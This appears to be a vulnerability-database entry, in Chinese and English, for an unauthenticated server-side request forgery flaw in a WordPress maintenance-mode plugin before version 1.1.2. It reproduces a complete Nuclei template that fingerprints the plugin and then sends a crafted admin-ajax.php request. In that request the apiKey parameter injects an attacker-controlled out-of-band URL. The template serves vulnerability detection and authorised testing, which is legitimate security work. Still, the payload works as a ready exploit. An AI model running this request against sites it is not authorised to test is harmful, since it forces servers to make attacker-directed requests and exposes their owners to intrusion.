---
title: 'wp-under-construction-ssrf: Under Construction, Coming Soon & Maintenance Mode < 1.1.2 - Server Side Request Forgery (SSRF)'
cve: ''
severity: 高危
type: ''
vendor: ''
product: wp-under-construction-ssrf
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-under-construction-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/DXPQVS-kB1Ctog8O7Ybx6w46SZBT4wjkWMi96xPUdxwMAPKUpwa8kSkUl6kB_H6s6tocN4q6Om21lOTO_glTtDfMPrA6LuTKytgFwt4HOL9gEnwvXY7eHlCIzFxGaP_6PSrOzf6_STvy7LhtzuvmLddGRF3zFDa-0u--EXt9vtlF
references:
- https://wpscan.com/vulnerability/24784c84-3efd-4166-81c1-e5a266562cfc/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/under-construction-maintenance-mode/under-construction-coming-soon-maintenance-mode-111-server-side-request-forgery
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/under-construction-maintenance-mode/under-construction-coming-soon-maintenance-mode-111-server-side-request-forgery-2
- https://github.com/projectdiscovery/nuclei-templates/issues/4332
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-under-construction-coming-soon-maintenance-mode-multiple-vulnerabilities-1-1-1/
- https://patchstack.com/database/wordpress/plugin/coming-soon/vulnerability/wordpress-coming-soon-page-under-construction-maintenance-mode-by-seedprod-plugin-6-19-8-server-side-request-forgery-ssrf-vulnerability
- https://seguridadwp.es/vulnerabilidades-wp/2021/02/under-construction-maintenance-mode-under-construction-coming-soon-maintenance-m-ede3dd59
- https://really-simple-ssl.com/component/under-construction-maintenance-mode/
---

# wp-under-construction-ssrf: Under Construction, Coming Soon & Maintenance Mode < 1.1.2 - Server Side Request Forgery (SSRF)

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DXPQVS-kB1Ctog8O7Ybx6w46SZBT4wjkWMi96xPUdxwMAPKUpwa8kSkUl6kB_H6s6tocN4q6Om21lOTO_glTtDfMPrA6LuTKytgFwt4HOL9gEnwvXY7eHlCIzFxGaP_6PSrOzf6_STvy7LhtzuvmLddGRF3zFDa-0u--EXt9vtlF) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：wp-under-construction-ssrf
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The includes/mc-get_lists.php file used the 'apiKey' POST parameter to create an https URL from it without sanitisation and called it with cURL, leading to a SSRF issue. The issue is exploitable via direct access to the affected file, and ucmm_mc_api AJAX call (available to both authenticated and unauthenticated users).

## PoC

```yaml
id: wp-under-construction-ssrf

info:
  name: Under Construction, Coming Soon & Maintenance Mode < 1.1.2 - Server Side Request Forgery (SSRF)
  author: Akincibor
  severity: high
  description: |
    The includes/mc-get_lists.php file used the 'apiKey' POST parameter to create an https URL from it without sanitisation and called it with cURL, leading to a SSRF issue. The issue is exploitable via direct access to the affected file, and ucmm_mc_api AJAX call (available to both authenticated and unauthenticated users).
  reference:
    - https://wpscan.com/vulnerability/24784c84-3efd-4166-81c1-e5a266562cfc
    - https://packetstormsecurity.com/files/161576/
  classification:
    cwe-id: CWE-99,CWE-918
  metadata:
    verified: true
    max-request: 2
  tags: ssrf,wp,wp-plugin,wordpress,unauth,wpscan,packetstorm,vuln

flow: http(1) && http(2)

http:
  - raw:
      - |
        GET /wp-content/plugins/under-construction-maintenance-mode/readme.txt HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: word
        internal: true
        words:
          - '= Under Construction'

  - raw:
      - |
        POST /wp-admin/admin-ajax.php HTTP/1.1
        Host: {{Hostname}}
        Origin: {{BaseURL}}
        Content-Type: application/x-www-form-urlencoded

        action=ucmm_mc_api&apiKey=-{{interactsh-url}}%2Ftest%2Ftest%2Ftest%3Fkey1%3Dval1%26dummy%3D

    matchers:
      - type: word
        part: interactsh_protocol # Confirms the HTTP Interaction
        words:
          - "http"
# digest: 4a0a00473045022100f0dc68814dfb8c430fe0df72483b39d7976fe7be879c353dfa3d83347d9a4fcd02200ca1efd1b01b43207e92f476187b7283ea5711202c253829bb4a23e5e3e94158:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wp-under-construction-ssrf-under-construction-coming-soon-maintenance-mode-1-1-2-server-si.yaml`](../../pocs/2025/2025_wp-under-construction-ssrf-under-construction-coming-soon-maintenance-mode-1-1-2-server-si.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wp-under-construction-ssrf.yaml
- https://wpscan.com/vulnerability/24784c84-3efd-4166-81c1-e5a266562cfc/
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/under-construction-maintenance-mode/under-construction-coming-soon-maintenance-mode-111-server-side-request-forgery
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/under-construction-maintenance-mode/under-construction-coming-soon-maintenance-mode-111-server-side-request-forgery-2
- https://github.com/projectdiscovery/nuclei-templates/issues/4332
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-under-construction-coming-soon-maintenance-mode-multiple-vulnerabilities-1-1-1/
- https://patchstack.com/database/wordpress/plugin/coming-soon/vulnerability/wordpress-coming-soon-page-under-construction-maintenance-mode-by-seedprod-plugin-6-19-8-server-side-request-forgery-ssrf-vulnerability
- https://seguridadwp.es/vulnerabilidades-wp/2021/02/under-construction-maintenance-mode-under-construction-coming-soon-maintenance-m-ede3dd59
- https://really-simple-ssl.com/component/under-construction-maintenance-mode/
